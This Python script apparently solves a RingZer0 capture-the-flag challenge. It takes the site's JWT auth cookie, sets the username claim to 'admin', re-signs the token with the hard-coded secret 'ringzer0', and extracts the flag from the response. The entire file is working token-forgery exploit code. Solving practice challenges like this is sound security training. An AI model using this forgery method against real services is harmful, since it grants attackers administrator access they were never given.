#!/usr/bin/env python3
import base64
import hashlib
import hmac
import json
import re
import urllib.error
import urllib.request

URL = "http://challenges.ringzer0ctf.com:10307/index.php"
SECRET = "ringzer0"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9a-f]+")


def b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64ud(segment):
    segment += "=" * ((4 - len(segment) % 4) % 4)
    return base64.urlsafe_b64decode(segment)


def encode_jwt(header, payload, secret):
    signing_input = (
        b64u(json.dumps(header, separators=(",", ":")).encode())
        + "."
        + b64u(json.dumps(payload, separators=(",", ":")).encode())
    )
    sig = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
    return signing_input + "." + b64u(sig)


def get_cookie():
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, newurl):
            return None

    opener = urllib.request.build_opener(NoRedirect)
    req = urllib.request.Request(URL, headers={"User-Agent": "codex-ringzer0-jwt-solve/1.0"})
    try:
        opener.open(req, timeout=10)
    except urllib.error.HTTPError as exc:
        headers = exc.headers
    else:
        raise RuntimeError("expected redirect with Set-Cookie")

    for cookie in headers.get_all("Set-Cookie") or []:
        if cookie.startswith("auth="):
            return cookie.split(";", 1)[0].split("=", 1)[1]
    raise RuntimeError("auth cookie not found")


def fetch_with_cookie(token):
    req = urllib.request.Request(
        URL,
        headers={
            "User-Agent": "codex-ringzer0-jwt-solve/1.0",
            "Cookie": "auth=" + token,
        },
    )
    with urllib.request.urlopen(req, timeout=10) as resp:
        return resp.read().decode("utf-8", "replace")


def main():
    issued = get_cookie()
    header_raw, payload_raw, _ = issued.split(".")
    header = json.loads(b64ud(header_raw))
    payload = json.loads(b64ud(payload_raw))
    payload["username"] = "admin"
    forged = encode_jwt(header, payload, SECRET)
    body = fetch_with_cookie(forged)
    match = FLAG_RE.search(body)
    if not match:
        raise SystemExit("flag not found; response=" + repr(body[:300]))
    print(match.group(0))


if __name__ == "__main__":
    main()
